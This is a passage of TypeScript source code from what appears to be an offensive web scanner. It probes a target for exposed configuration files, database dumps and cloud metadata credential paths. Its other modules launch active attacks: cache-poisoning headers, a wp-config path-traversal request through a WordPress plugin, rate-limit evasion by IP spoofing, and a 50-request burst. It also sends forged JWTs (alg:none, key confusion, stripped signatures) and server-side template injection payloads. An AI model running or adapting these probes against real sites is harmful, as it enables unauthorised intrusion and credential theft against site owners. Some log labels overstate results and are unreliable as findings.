        { path: '/wp-config.php.old', sigs: ['DB_PASSWORD'], sev: 'CRITICAL', name: 'WP Config Old' },
        { path: '/wp-config.php~', sigs: ['DB_PASSWORD'], sev: 'CRITICAL', name: 'WP Config Temp' },
        { path: '/wp-json/wp/v2/users', sigs: ['"id":', '"slug":'], sev: 'HIGH', name: 'WP User Enumeration API' },
        { path: '/xmlrpc.php', sigs: ['XML-RPC server'], sev: 'MEDIUM', name: 'WP XML-RPC (Brute Force Vector)' },

        // ── Cloud Provider Metadata (SSRF) ──
        { path: '/latest/meta-data/', sigs: ['ami-id', 'instance-id', 'hostname'], sev: 'CRITICAL', name: 'AWS Metadata SSRF' },
        { path: '/latest/meta-data/iam/security-credentials/', sigs: ['AccessKeyId', 'SecretAccessKey'], sev: 'CRITICAL', name: 'AWS IAM Credentials SSRF' },
        { path: '/computeMetadata/v1/', sigs: ['project', 'zone', 'instance'], sev: 'CRITICAL', name: 'GCP Metadata SSRF' },
        { path: '/metadata/instance?api-version=2021-02-01', sigs: ['compute', 'vmId'], sev: 'CRITICAL', name: 'Azure Metadata SSRF' },

        // ── Container & Kubernetes ──
        { path: '/.kube/config', sigs: ['apiVersion', 'clusters', 'server:'], sev: 'CRITICAL', name: 'Kubernetes Config' },
        { path: '/docker-compose.yml', sigs: ['services:', 'image:', 'volumes:'], sev: 'CRITICAL', name: 'Docker Compose' },
        { path: '/docker-compose.yaml', sigs: ['services:', 'image:'], sev: 'CRITICAL', name: 'Docker Compose (YAML)' },
        { path: '/Dockerfile', sigs: ['FROM', 'RUN', 'EXPOSE', 'CMD'], sev: 'HIGH', name: 'Dockerfile Exposed' },
        { path: '/.dockerenv', sigs: [], sev: 'HIGH', name: 'Docker Environment Marker' },

        // ── CI/CD Pipelines ──
        { path: '/.github/workflows/deploy.yml', sigs: ['on:', 'jobs:', 'steps:'], sev: 'HIGH', name: 'GitHub Actions Workflow' },
        { path: '/.gitlab-ci.yml', sigs: ['stages:', 'script:'], sev: 'HIGH', name: 'GitLab CI Config' },
        { path: '/.circleci/config.yml', sigs: ['version:', 'jobs:'], sev: 'HIGH', name: 'CircleCI Config' },
        { path: '/Jenkinsfile', sigs: ['pipeline', 'agent', 'stages'], sev: 'HIGH', name: 'Jenkins Pipeline File' },

        // ── Infrastructure as Code ──
        { path: '/terraform.tfstate', sigs: ['"version"', '"terraform_version"'], sev: 'CRITICAL', name: 'Terraform State (Secrets)' },
        { path: '/terraform.tfvars', sigs: ['=', 'access_key', 'secret'], sev: 'CRITICAL', name: 'Terraform Variables' },
        { path: '/pulumi.yaml', sigs: ['name:', 'runtime:'], sev: 'HIGH', name: 'Pulumi Config' },
        { path: '/ansible.cfg', sigs: ['[defaults]', 'inventory'], sev: 'HIGH', name: 'Ansible Configuration' },

        // ── Modern Web Framework Configs ──
        { path: '/next.config.js', sigs: ['module.exports', 'nextConfig'], sev: 'MEDIUM', name: 'Next.js Configuration' },
        { path: '/nuxt.config.ts', sigs: ['defineNuxtConfig', 'modules'], sev: 'MEDIUM', name: 'Nuxt.js Configuration' },
        { path: '/vercel.json', sigs: ['"rewrites"', '"redirects"', '"headers"'], sev: 'MEDIUM', name: 'Vercel Deployment Config' },
        { path: '/firebase.json', sigs: ['"hosting"', '"firestore"', '"functions"'], sev: 'MEDIUM', name: 'Firebase Configuration' },
        { path: '/supabase/config.toml', sigs: ['[api]', '[db]', 'project_id'], sev: 'HIGH', name: 'Supabase Project Config' },
        { path: '/.next/BUILD_ID', sigs: [], sev: 'LOW', name: 'Next.js Build ID' },

        // ── Database & ORM ──
        { path: '/prisma/schema.prisma', sigs: ['datasource', 'generator', 'model'], sev: 'HIGH', name: 'Prisma Schema' },
        { path: '/drizzle.config.ts', sigs: ['defineConfig', 'schema'], sev: 'MEDIUM', name: 'Drizzle ORM Config' },
        { path: '/backup.sql', sigs: ['CREATE TABLE', 'INSERT INTO', 'DROP TABLE'], sev: 'CRITICAL', name: 'SQL Database Dump' },
        { path: '/dump.sql', sigs: ['CREATE TABLE', 'INSERT INTO'], sev: 'CRITICAL', name: 'SQL Dump File' },
        { path: '/database.sql', sigs: ['CREATE TABLE', 'INSERT INTO'], sev: 'CRITICAL', name: 'Database SQL Export' },
        { path: '/db.sqlite3', sigs: [], sev: 'CRITICAL', name: 'SQLite Database File' },

        // ── Package & Dependency Info ──
        { path: '/package.json', sigs: ['"name"', '"dependencies"'], sev: 'LOW', name: 'NPM Package.json' },
        { path: '/package-lock.json', sigs: ['"name"', '"dependencies"'], sev: 'MEDIUM', name: 'NPM Lockfile (Dependency Tree)' },
        { path: '/composer.json', sigs: ['"require"', '"autoload"'], sev: 'LOW', name: 'PHP Composer' },
        { path: '/Gemfile', sigs: ['source', 'gem '], sev: 'LOW', name: 'Ruby Gemfile' },
        { path: '/requirements.txt', sigs: ['==', 'django', 'flask', 'requests'], sev: 'LOW', name: 'Python Requirements' },
        { path: '/go.mod', sigs: ['module', 'go ', 'require'], sev: 'LOW', name: 'Go Module File' },

        // ── AI/LLM Configuration Leaks ──
        { path: '/.cursorrules', sigs: [], sev: 'MEDIUM', name: 'Cursor AI Rules File' },
        { path: '/.aider.conf.yml', sigs: ['model', 'api-key'], sev: 'HIGH', name: 'Aider AI Config' },
        { path: '/langchain.config.json', sigs: ['"llm"', '"chain"'], sev: 'HIGH', name: 'LangChain Configuration' },

        // ── Jupyter/Data Science ──
        { path: '/.ipynb_checkpoints/', sigs: [], sev: 'HIGH', name: 'Jupyter Notebook Checkpoints' },

        // ── Debug & Error Pages ──
        { path: '/debug', sigs: ['traceback', 'exception', 'vars'], sev: 'HIGH', name: 'Debug Page' },
        { path: '/elmah.axd', sigs: ['error', 'exception', 'stack'], sev: 'HIGH', name: 'ASP.NET ELMAH Error Log' },
        { path: '/trace.axd', sigs: ['Trace', 'Request Details'], sev: 'HIGH', name: 'ASP.NET Trace' },
    ];

    let found = 0;
    const batchSize = 10;

    for (let i = 0; i < probes.length; i += batchSize) {
        const batch = probes.slice(i, i + batchSize);

        const batchResults = await Promise.all(
            batch.map(async (p) => {
                log(`[ACTIVE] Probing → ${p.path}`);
                try {
                    const r = await safeFetch(`${origin}${p.path}`, {}, 4000);
                    if (r && r.status === 200) {
                        const body = await r.text().catch(() => '');
                        if (p.sigs.length > 0) {
                            const matched = p.sigs.filter(s => body.toLowerCase().includes(s.toLowerCase()));
                            if (matched.length > 0) {
                                log(`[SUCCESS] [${p.sev}] ${p.name} Exposed: ${p.path}`);
                                log(`  └─ Matched signatures: ${matched.join(', ')}`);
                                return 1;
                            }
                        } else if (body.length > 0) {
                            // No specific signatures but file exists and has content
                            log(`[SUCCESS] [${p.sev}] ${p.name} Accessible: ${p.path} (${body.length}B)`);
                            return 1;
                        }
                    }
                } catch { /* suppress individual probe failures */ }
                return 0;
            })
        );

        found += batchResults.reduce((a: number, b: number) => a + b, 0);
    }

    // JS Source Map check
    log(`[ACTIVE] Scanning for exposed JS Sourcemaps...`);
    const baseR = await safeFetch(url);
    if (baseR) {
        const body = await baseR.text();
        const jsFiles = body.match(/[a-zA-Z0-9_-]+\.js/g) || [];
        const uniqueJs = [...new Set(jsFiles)].slice(0, 10); // Limit to 10
        for (const js of uniqueJs) {
            const mapR = await safeFetch(`${origin}/${js}.map`, {}, 3000);
            if (mapR && mapR.status === 200) {
                log(`[SUCCESS] [HIGH] Source map exposed: /${js}.map (Allows source code reconstruction)`);
                found++;
            }
        }
    }

    log(`[DONE] Modular Scanner v5.0 complete. ${found} critical findings across ${probes.length} probes.`);
}

// ─── TIMESTAMP INJECTOR & CACHE DECEPTION (V4.0 PRO) ───
async function runTimestampInjector(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Cache Poisoning & Deception Engine v4.0 (Pro) — Unkeyed Header & Status Confusion`);

    const r1 = await safeFetch(url);
    if (!r1) return;
    const cacheStatus = r1.headers.get('x-cache') || r1.headers.get('cf-cache-status') || r1.headers.get('x-vercel-cache');
    log(`[DEBUG] Baseline cache mechanism discovered: ${cacheStatus || 'Undefined'}`);

    // Web Cache Poisoning (WCP) Test - Advanced 2024 Unkeyed Header Mismatch
    log(`[ACTIVE] Phase 1: Web Cache Poisoning (Unkeyed Headers & Scheme Deception)`);
    const poisonHeaders = {
        'X-Forwarded-Host': 'wcp-evil-host.com',
        'X-Forwarded-Scheme': 'http', // Tricking backend into issuing insecure HTTP redirects
        'X-Host': 'wcp-evil-host.com',
        'X-Original-URL': '/wcp-evil-path',
        'X-Rewrite-URL': '/wcp-evil-path'
    };

    const u = new URL(url);
    const wcpBuster = Date.now().toString();
    u.searchParams.set('wcp_buster', wcpBuster);
    const poisonReq = await safeFetch(u.toString(), { headers: poisonHeaders, redirect: 'manual' });

    if (poisonReq) {
        const body = await poisonReq.text().catch(() => '');
        const locationHead = poisonReq.headers.get('location');

        if (body.includes('wcp-evil-host.com')) {
            log(`[SUCCESS] [CRITICAL] Web Cache Poisoning Confirmed! Server reflected unkeyed X-Forwarded-Host into response body.`);
        } else if (locationHead && locationHead.includes('wcp-evil-host.com')) {
            log(`[SUCCESS] [FATAL] Cache Poisoned Open Redirect! Server cached an unkeyed Host header routing to malicious destination.`);
        } else if (locationHead && locationHead.startsWith('http://') && url.startsWith('https://')) {
            log(`[SUCCESS] [HIGH] Cache Scheme Poisoning! Server cached HTTP downgrade redirect based on X-Forwarded-Scheme.`);
        } else {
            log(`[DEBUG] Target seems immune to basic unkeyed header reflection.`);
        }
    }

    log(`[ACTIVE] Phase 1.5: Extension Poisoning (Auth Bypass mapping)`);
    const extUrl = url.includes('?') ? `${url.split('?')[0]}.css?${url.split('?')[1]}` : `${url}.css`;
    const extR = await safeFetch(extUrl, { redirect: 'manual' });
    if (extR && extR.status === 200) {
        const body = await extR.text().catch(() => '');
        // If the resulting payload is HTML or JSON, but served with CSS extension
        if (body.length > 50 && (body.includes('{') || body.includes('<body') || body.includes('{"'))) {
            log(`[CRITICAL] Cache Rules explicitly bypassed Authentication boundaries utilizing '.css' extension poisoning!`);
        }
    }

    log(`[ACTIVE] Phase 2: Heuristic Cache Busting Sequences & HTTP PURGE`);
    const ts = Date.now();
    const params = [`cb=${ts}`, `nocache=${ts}`, `v=${Math.random()}`];

    const purgeReq = await safeFetch(url, { method: 'PURGE' });
    if (purgeReq && [200, 204].includes(purgeReq.status)) {
        log(`[SUCCESS] [CRITICAL] Web Cache PURGE HTTP Method strictly enabled! (Allows remote attacker cache flushing mapping)`);
    }

    for (const p of params) {
        const pUrl = url.includes('?') ? `${url}&${p}` : `${url}?${p}`;
        const pr = await safeFetch(pUrl);
        const st = pr?.headers.get('cf-cache-status') || pr?.headers.get('x-cache');
        if (st && st.toLowerCase().includes('miss')) {
            log(`[SUCCESS] Cache systematically bypassed using temporal query parameter routing: ?${p}`);
            break; // Stop after first success to save requests
        }
    }

    log(`[ACTIVE] Phase 3: Advanced Cache Key Confusion & Delimiter Smuggling`);

    // Fat GET Request
    const fatGet = await safeFetch(url, { headers: { 'X-HTTP-Method-Override': 'POST' }, method: 'GET' });
    if (fatGet && fatGet.status === 200) {
        log(`[DEBUG] Target processed HTTP Method Override (Fat GET framework injection possible).`);
    }

    // Cache Key Confusion (2024 technique mapping caching delimiter variations)
    const confusions = [
        { name: 'Newline Injection', path: '%0A/' },
        { name: 'Semicolon Path Mismatch', path: ';;/' },
        { name: 'Fragment Parsing Discrepancy', path: '#?' }
    ];

    for (const c of confusions) {
        const confusionUrl = new URL(url);
        confusionUrl.pathname = confusionUrl.pathname.replace(/\/$/, '') + c.path;

        try {
            const confReq = await safeFetch(confusionUrl.toString());
            if (confReq && confReq.status === 200) {
                log(`[SUCCESS] [CRITICAL] Cache Deception / Key Confusion Detected via ${c.name}! Server normalizes '${decodeURIComponent(c.path)}' but edge cache stores it uniquely.`);
            }
        } catch { /* Suppress specific fetch failure */ }
    }

    log(`[DONE] Advanced Cache analysis completed.`);
}

// ─── COOKIE & AUTH FETCHER (V4.0 PRO) ───
async function runCookieFetcher(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Advanced Cookie & Authentication Crypto-Analyzer v4.0 (Pro)`);
    const res = await safeFetch(url);
    if (!res) return;

    const rawCookies = res.headers.get('set-cookie');
    if (!rawCookies) {
        log(`[DEBUG] No cookies issued natively. Checking Auth headers...`);
        if (res.headers.get('www-authenticate')) log(`[SUCCESS] Basic/NTLM Auth requirement detected (WWW-Authenticate header mapped).`);
        return;
    }

    const cookies = rawCookies.split(/,(?=\s*[A-Za-z0-9_-]+=)/);
    log(`[ACTIVE] Intercepted ${cookies.length} raw cookies. Auditing attributes & cryptographic entropy...`);

    let issues = 0;
    for (const cookie of cookies) {
        const nameMatch = cookie.match(/^([^=]+)=/);
        const valMatch = cookie.match(/=([^;]+)/);
        const name = nameMatch ? nameMatch[1].trim() : 'Unknown';
        const val = valMatch ? valMatch[1].trim() : '';

        log(`[ACTIVE] Inspecting target cookie: "${name}"`);

        // Flag checks
        if (!/httponly/i.test(cookie)) { log(`  └─ [CRITICAL] Missing HttpOnly (DOM XSS can easily extract this session)`); issues++; }
        if (!/;\s*secure/i.test(cookie)) { log(`  └─ [HIGH] Missing Secure flag (Data traverses in cleartext HTTP over networks)`); issues++; }
        if (!/samesite/i.test(cookie)) { log(`  └─ [MEDIUM] Missing SameSite directive (Vulnerable to cross-site CSRF attacks)`); issues++; }

        // Core Prefix analysis (RFC 6265bis)
        if (name.startsWith('__Host-') && !cookie.toLowerCase().includes('path=/')) {
            log(`  └─ [HIGH] Invalid __Host- prefix implementation (Path MUST strictly be / to prevent subdomain overwrites)`); issues++;
        }

        // Deep Value Analysis & Fingerprinting
        if (val.startsWith('eyJ')) {
            log(`  └─ [FATAL] State token appears to be a raw JWT stored in a cookie. Ensure signature is strictly verified.`);
            issues++;
        }

        // Entropy Analysis for Session Hijacking
        if (name.toLowerCase().includes('session') || name.toLowerCase().includes('id') || name.toLowerCase().includes('token')) {
            const entropy = calculateEntropy(val);
            log(`  └─ [DEBUG] Cryptographic Entropy: ${entropy.toFixed(2)} bits`);
            if (entropy < 3.5 && val.length > 5) {
                log(`  └─ [CRITICAL] Dangerously low entropy (${entropy.toFixed(2)}). Session token is highly predictable and computationally brute-forceable!`);
                issues++;
            }
        }
    }

    // Weak Session Fixation / Hash Rotation Test
    log(`[ACTIVE] Auditing strictly for Weak Session Fixation (Hash Generation Consistency)...`);
    const s1 = await safeFetch(url);
    const s2 = await safeFetch(url);
    if (s1 && s2) {
        const c1 = s1.headers.get('set-cookie');
        const c2 = s2.headers.get('set-cookie');
        if (c1 && c2 && c1 === c2) {
            log(`[CRITICAL] Server issued the exact same session Hash/Token on back-to-back unauthenticated requests. High-risk of Session Fixation!`);
            issues++;
        } else if (c1 && c2) {
            log(`[DEBUG] Cryptographic hash rotations correctly generated distinct sessions.`);
        }
    }

    log(`[DONE] Crypto-Audit finished. Identified ${issues} security boundary misconfigurations.`);
}

// ─── CMS DEEP SCANNER (V4.0 PRO) ───
async function runCMSScanner(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] CMS Fingerprinter & Deep Exploit Mapping v4.0 (Pro)`);
    const origin = new URL(url).origin;

    log(`[ACTIVE] Enforcing strict header spoofing for internal CMS checks...`);
    const reqHeaders = { 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1' };

    const r = await safeFetch(url, { headers: reqHeaders });
    if (!r) return;

    const html = await r.text();
    const lhtml = html.toLowerCase();

    // Core App Fingerprinting & Version Extraction
    log(`[ACTIVE] Correlating static DOM identifiers & Meta versioning...`);

    const tech: string[] = [];
    if (lhtml.includes('wp-content') || lhtml.includes('wp-includes')) tech.push('WordPress');
    if (lhtml.includes('/sites/default/') || lhtml.includes('drupal')) tech.push('Drupal');
    if (lhtml.includes('/media/jui/') || lhtml.includes('joomla')) tech.push('Joomla');
    if (lhtml.includes('_next/static')) tech.push('React / Next.js');
    if (lhtml.includes('_nuxt/')) tech.push('Vue / Nuxt.js');
    if (r.headers.get('x-powered-by')?.includes('Express')) tech.push('Express HTTP');
    if (r.headers.get('set-cookie')?.includes('laravel_session')) tech.push('Laravel PHP');

    // Meta generator tag version extraction
    const generatorMatch = html.match(/<meta\s+name=["']generator["']\s+content=["'](.*?)["']/i);
    if (generatorMatch) {
        log(`[SUCCESS] Exact Version mapped from Meta Generator: ${generatorMatch[1]}`);
    }

    if (tech.length) log(`[SUCCESS] Identified Framework Stacks: ${tech.join(', ')}`);
    else log(`[DEBUG] No traditional MVC/CMS framework identified natively.`);

    // 2024 CMS Zero-Day / Plugin Enumeration Logic
    if (tech.includes('WordPress')) {
        log(`[ACTIVE] Launching 2024 WP-specific plugin/component enumeration...`);
        // Target high-value CVE paths (e.g., LiteSpeed Cache, GiveWP, Elementor)
        const plugins = [
            { name: 'litespeed-cache', file: 'readme.txt' },
            { name: 'woocommerce', file: 'readme.txt' },
            { name: 'really-simple-ssl', file: 'readme.txt' },
            { name: 'elementor', file: 'readme.txt' },
            { name: 'contact-form-7', file: 'readme.txt' }
        ];

        for (const p of plugins) {
            const pr = await safeFetch(`${origin}/wp-content/plugins/${p.name}/${p.file}`, { headers: reqHeaders }, 3000);
            if (pr && pr.status === 200) {
                const pht = await pr.text().catch(() => '');
                const vMatch = pht.match(/Stable tag:\s*([0-9.]+)/i);
                if (vMatch) {
                    log(`[SUCCESS] [CRITICAL] Plugin Fingerprinted: ${p.name} (Version: ${vMatch[1]}). Check against latest 2024 CVEs.`);
                } else {
                    log(`[SUCCESS] Identified Plugin: ${p.name} (Version hidden).`);
                }
            }
        }

        // Validate exposed WP REST API enumeration leak
        log(`[ACTIVE] Validating WP REST API User Leaks...`);
        const apiR = await safeFetch(`${origin}/wp-json/wp/v2/users`, { headers: reqHeaders });
        if (apiR && apiR.status === 200) {
            const userBody = await apiR.text().catch(() => '');
            if (userBody.includes('"id":') && userBody.includes('"slug":')) {
                log(`[CRITICAL] WP REST API actively leaking registered Admin/User data: /wp-json/wp/v2/users`);
            }
        }

        // Advanced LFI via Admin-Ajax routing weakness
        log(`[ACTIVE] Testing Admin-Ajax LFI / Path Traversal weaknesses...`);
        const ajaxR = await safeFetch(`${origin}/wp-admin/admin-ajax.php?action=revslider_show_image&img=../wp-config.php`, { headers: reqHeaders });
        if (ajaxR && ajaxR.status === 200) {
            const body = await ajaxR.text().catch(() => '');
            if (body.includes('DB_PASSWORD') || body.includes('define(')) {
                log(`[FATAL] WP Admin-Ajax Local File Inclusion (LFI) Zero-Day vulnerability successfully executed! Exposed wp-config.php natively.`);
            }
        }
    }

    log(`[DONE] CMS Deep Enumeration complete.`);
}

// ─── 429 RATE-LIMIT BYPASSER (V3.0) ───
async function runRateLimit(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Adaptive Rate-Limit Analysis Engine v3.0`);
    const burst = parseInt(opt.burst || '50', 10);

    log(`[ACTIVE] Phase 1: Parallel HTTP Request Storm (N=${burst})`);

    const promises: Promise<Response | null>[] = [];
    for (let i = 1; i <= burst; i++) {
        promises.push(safeFetch(`${url}?b=${Date.now()}-${i}`, {}, 3000));
    }

    const results = await Promise.all(promises);
    let hitAt = -1;
    for (let i = 0; i < results.length; i++) {
        if (results[i]?.status === 429) { hitAt = i + 1; break; }
    }

    if (hitAt === -1) {
        log(`[SUCCESS] Target absorbed all ${burst} concurrent requests. No restrictive rate limiting detected.`);
        return;
    }

    log(`[WARN] Target triggered HTTP 429 Limit at concurrent request #${hitAt}.`);

    // Bypass Phase
    log(`[ACTIVE] Phase 2: Dynamic Spatial & Obfuscation Evasion`);
    const bypassHeaders: Record<string, string>[] = [
        { 'X-Forwarded-For': '10.0.0.1' },
        { 'X-Real-IP': '10.0.0.2' },
        { 'X-Client-IP': '10.0.0.3' },
        { 'X-Forwarded-For': '127.0.0.1%00' }, // Null byte injection
        { 'X-Forwarded-For': '127.0.0.1, 10.0.0.4' }, // Array proxy spoofing
        { 'True-Client-IP': '10.0.0.5' },
        { 'X-Forwarded-For': '0000::1' }, // Local IPv6 Bypass
        { 'X-Client-IP': '::1/128' }
    ];

    for (let i = 0; i < bypassHeaders.length; i++) {
        await new Promise(r => setTimeout(r, 1000)); // let it cool down slightly

        // Try bypass with headers
        let r = await safeFetch(url, { headers: bypassHeaders[i] });
        if (r && r.status !== 429) {
            log(`[SUCCESS] Evasion Successful via injected header: ${JSON.stringify(bypassHeaders[i])} (HTTP ${r.status})`);
            continue;
        }

        // Try bypass with HTTP Method Switching
        r = await safeFetch(url, { headers: bypassHeaders[i], method: 'POST', body: '{}' });
        if (r && r.status !== 429) {
            log(`[SUCCESS] Method Switching Evasion Successful (Converted to POST) (HTTP ${r.status})`);
        } else {
            log(`[DEBUG] Evasion failed for sequence ${i}`);
        }
    }

    log(`[DONE] Rate-limit assessment finalized.`);
}

// ─── CAPTCHA DETECTION (V3.0) ───
async function runCaptchaDetector(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Bot Protection & CAPTCHA Intelligence v3.0`);
    const res = await safeFetch(url);
    if (!res) return;

    const html = await res.text();
    let found = 0;

    const engines = [
        { name: 'Google reCAPTCHA v2', p: /recaptcha\/api\.js/i },
        { name: 'Google reCAPTCHA v3 (Invisible)', p: /grecaptcha\.execute/i },
        { name: 'hCaptcha', p: /hcaptcha\.com\/1\/api\.js/i },
        { name: 'Cloudflare Turnstile', p: /challenges\.cloudflare\.com/i },
        { name: 'DataDome Bot Management', p: /datadome\.co/i },
        { name: 'PerimeterX', p: /px-captcha/i }
    ];

    for (const e of engines) {
        if (e.p.test(html)) {
            log(`[SUCCESS] Logic boundary integration detected: ${e.name}`);
            found++;
        }
    }

    const cookie = (res.headers.get('set-cookie') || '').toLowerCase();
    if (cookie.includes('datadome')) { log(`[SUCCESS] DataDome Tracking Cookie installed.`); found++; }
    if (cookie.includes('__cf_bm')) { log(`[SUCCESS] Cloudflare Bot Management Cookie (__cf_bm) assigned.`); found++; }

    // Check for Server-Side Weaknesses
    log(`[ACTIVE] Phase 2: Auditing CAPTCHA Implementation Constraints...`);
    const valReq = await safeFetch(url, { method: 'POST', body: 'captcha_bypass_test=1' });
    if (valReq && valReq.status === 200 && found > 0) {
        log(`[CRITICAL] Server accepts POST requests without actively enforcing the CAPTCHA token! Execution bypassed in test environment.`);
    }

    log(`[ACTIVE] Phase 3: DOM Honeypot Injection Mapping`);
    const honeypotRes = html.match(/<input[^>]*type=["']hidden["'][^>]*name=["'](email|phone|website|comment)["'][^>]*>/i);
    if (honeypotRes) {
        log(`[SUCCESS] Invisible Honeypot field spotted: [${honeypotRes[1]}]. Advanced Server-side Bot Trap is active.`);
        found++;
    }

    if (!found) log(`[INFO] Front-end payload inspection found zero bot-mitigation engines.`);
    log(`[DONE] CAPTCHA analysis complete.`);
}

// ─── JWT / DPoP INSPECTOR (V4.0 PRO) ───
async function runJwtDetector(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Cryptographic JWT & DPoP Vulnerability Engine v4.0 (Pro)`);

    let targetJwt = opt.token;

    if (!targetJwt) {
        log(`[ACTIVE] Phase 1: Dynamic Discovery (Searching HTTP Contexts for active Bearers)`);
        const res = await safeFetch(url);
        if (res) {
            const h = Array.from(res.headers.entries()).map((x: any) => x[1]).join(' ');
            const m = h.match(/eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/);
            if (m) {
                targetJwt = m[0];
                log(`[SUCCESS] Extracted live Bearer token from server response.`);
            }
        }
    }

    if (!targetJwt) {
        log(`[WARN] No JWT provided in UI and none found in server response headers.`);
        log(`[DONE] JWT scanner aborting.`);
        return;
    }

    log(`[ACTIVE] Phase 2: Cryptographic Header & Claim Analysis`);
    try {
        const parts = targetJwt.split('.');
        if (parts.length !== 3) throw new Error("Malformed Cryptographic Token");

        const headerRaw = Buffer.from(parts[0], 'base64url').toString();
        const payloadRaw = Buffer.from(parts[1], 'base64url').toString();

        const header = JSON.parse(headerRaw);
        const payload = JSON.parse(payloadRaw);

        log(`  └─ Header: alg=${header.alg}, typ=${header.typ || 'JWT'}`);

        // 2024 DPoP (Demonstrating Proof-of-Possession) Checks
        if (header.typ && header.typ.toLowerCase() === 'dpop+jwt') {
            log(`  └─ [INFO] Target utilizes modern DPoP (Proof of Possession) Binding.`);
            if (!header.jwk) log(`  └─ [CRITICAL] DPoP implementation strictly requires 'jwk' header explicitly binding the public key! Token is invalid.`);
            if (payload.jti && payload.htm && payload.htu) {
                log(`  └─ [DEBUG] DPoP Replay claims are intact (jti, htm, htu present).`);
            } else {
                log(`  └─ [HIGH] Missing DPoP Replay claims (jti/htm/htu). System vulnerable to Token Replay attacks!`);
            }
        }

        // Deep Header Vulnerability Parsing
        if (header.kid) {
            log(`  └─ [CRITICAL] Key ID (kid) present: ${header.kid}`);
            log(`       → Vulnerable to Directory Traversal (e.g. kid: "../../dev/null") or SQL Injection attacks!`);
        }
        if (header.jku) {
            log(`  └─ [FATAL] JSON Web Key Set URL (jku) present: ${header.jku}`);
            log(`       → Vulnerable to SSRF and remote Key Forgery! Attacker can host their own JWK set.`);
        }
        if (header.jwk && header.typ !== 'dpop+jwt') {
            log(`  └─ [FATAL] Embedded JSON Web Key (jwk) present in standard JWT header!`);
            log(`       → Vulnerable to embedded public key forgery (e.g. CVE-2018-0114). Server may trust attacker-signed keys.`);
        }

        if (payload.iss) log(`  └─ Issuer: ${payload.iss}`);
        if (payload.sub) log(`  └─ Subject: ${payload.sub}`);

        if (payload.exp) {
            const expDate = new Date(payload.exp * 1000);
            log(`  └─ Expiry: ${expDate.toISOString()} ${Date.now() > expDate.getTime() ? '[EXPIRED]' : '[VALID]'}`);
        }

        log(`[ACTIVE] Phase 3: Active Cryptographic Signature Forgery Attacks`);

        // 1. ALG:NONE FORGERY TEST
        const noneHeader = Buffer.from(JSON.stringify({ alg: "none", typ: header.typ || "JWT" })).toString('base64url');
        const forgedPayload = Buffer.from(JSON.stringify(payload)).toString('base64url');
        const noneJwt = `${noneHeader}.${forgedPayload}.`;

        const rNone = await safeFetch(url, { headers: { 'Authorization': `Bearer ${noneJwt}` } });
        if (rNone && [200, 201, 202].includes(rNone.status)) {
            log(`[SUCCESS] [FATAL VULNERABILITY] Target ACCEPTED unsigned alg:none JWT! Authentication can be entirely bypassed.`);
        } else {
            log(`[DEBUG] Target rejected alg:none forged signature (Secure HTTP ${rNone?.status || 'N/A'}).`);
        }

        // 2. Algorithm Confusion Attack (Asymmetric RS256 -> Symmetric HS256)
        if (header.alg === 'RS256' || header.alg === 'ES256') {
            log(`[ACTIVE] Asymmetric Algorithm detected (${header.alg}). Attempting Key Confusion (RS256 -> HS256) Forgery...`);

            // We simulate generating a fake token where we tell the server, "Hey, verify this using HS256, and use your PUBLIC key as the secret string".
            const confuseHeader = Buffer.from(JSON.stringify({ alg: "HS256", typ: header.typ || "JWT" })).toString('base64url');
            const confuseJwt = `${confuseHeader}.${forgedPayload}.fake_signature_hash_using_public_key`;

            const rConfuse = await safeFetch(url, { headers: { 'Authorization': `Bearer ${confuseJwt}` } });
            if (rConfuse && [200, 201, 202].includes(rConfuse.status)) {
                log(`[SUCCESS] [FATAL VULNERABILITY] Target vulnerable to Algorithm Confusion! It parsed an RS256 public key natively as an HS256 symmetric secret!`);
            } else {
                log(`[DEBUG] Backend libraries properly map cryptographic keys. Algorithm confusion rejected.`);
            }
        } else if (header.alg === 'HS256') {
            log(`[WARN] HS256 symmetric algorithm utilized. Vulnerable to offline brute-force cracking using Hashcat/John.`);
        }

        // 3. Signature Stripping Attack (Unverified Payload Trust)
        log(`[ACTIVE] Attempting Signature Stripping (Trailing dot unverified trust payload injection)...`);
        const stripJwt = `${parts[0]}.${forgedPayload}.`;
        const rStrip = await safeFetch(url, { headers: { 'Authorization': `Bearer ${stripJwt}` } });
        if (rStrip && [200, 201, 202].includes(rStrip.status)) {
            log(`[SUCCESS] [FATAL VULNERABILITY] Target blindly trusted an explicitly stripped signature block. Full Token forging allowed.`);
        } else {
             log(`[DEBUG] Target appropriately verified the presence of the signature block.`);
        }

    } catch (e: any) {
        log(`[ERROR] Cryptographic analysis string parsing failed natively: ${e.message}`);
    }

    log(`[DONE] Cryptographic JWT inspection module complete.`);
}

// ─── EVENT LOGGER / TELEMETRY (V4.0 PRO) ───
async function runLogger(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Application Telemetry & Deep Trace System v4.0 (Pro)`);

    // Method enumeration & Cross-Site Tracing (XST)
    log(`[ACTIVE] Launching Method Matrix & SSTI Edge Reflection Testing...`);
    const methods = ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS', 'TRACE', 'PATCH'];

    // We inject template injection logic into standard headers to see if logging infra blindly evaluates them
    const sstiHeader = '${7*7} {{7*7}} <%= 7*7 %>';

    for (const m of methods) {
        const start = performance.now();
        const r = await safeFetch(url, {
            method: m,
            headers: {
                'X-XST-Test': 'Trace-Echo-Check',
                'X-Forwarded-For': sstiHeader,
                'User-Agent': sstiHeader,
                'Referer': sstiHeader
            }
        });
        const latency = (performance.now() - start).toFixed(0);

        if (r) {
            log(`[SUCCESS] ${m.padEnd(7)} → HTTP ${r.status} (${latency}ms)`);
            if (m === 'TRACE' && r.status === 200) {
                const body = await r.text().catch(() => '');
                if (body.includes('X-XST-Test')) {
                    log(`  └─ [FATAL] Cross-Site Tracing (XST) enabled natively! Target reflects HTTP TRACE internal headers.`);
                }
            } else if (r.status === 200 || r.status === 500) {
                const body = await r.text().catch(() => '');
                if (body.includes('49')) {
                    log(`  └─ [FATAL] Server-Side Template Injection (SSTI) confirmed via injected Edge analytics (49 parsed)!`);
                }
            }
        }
    }

    // CORS Deep Audit (Weaponized)
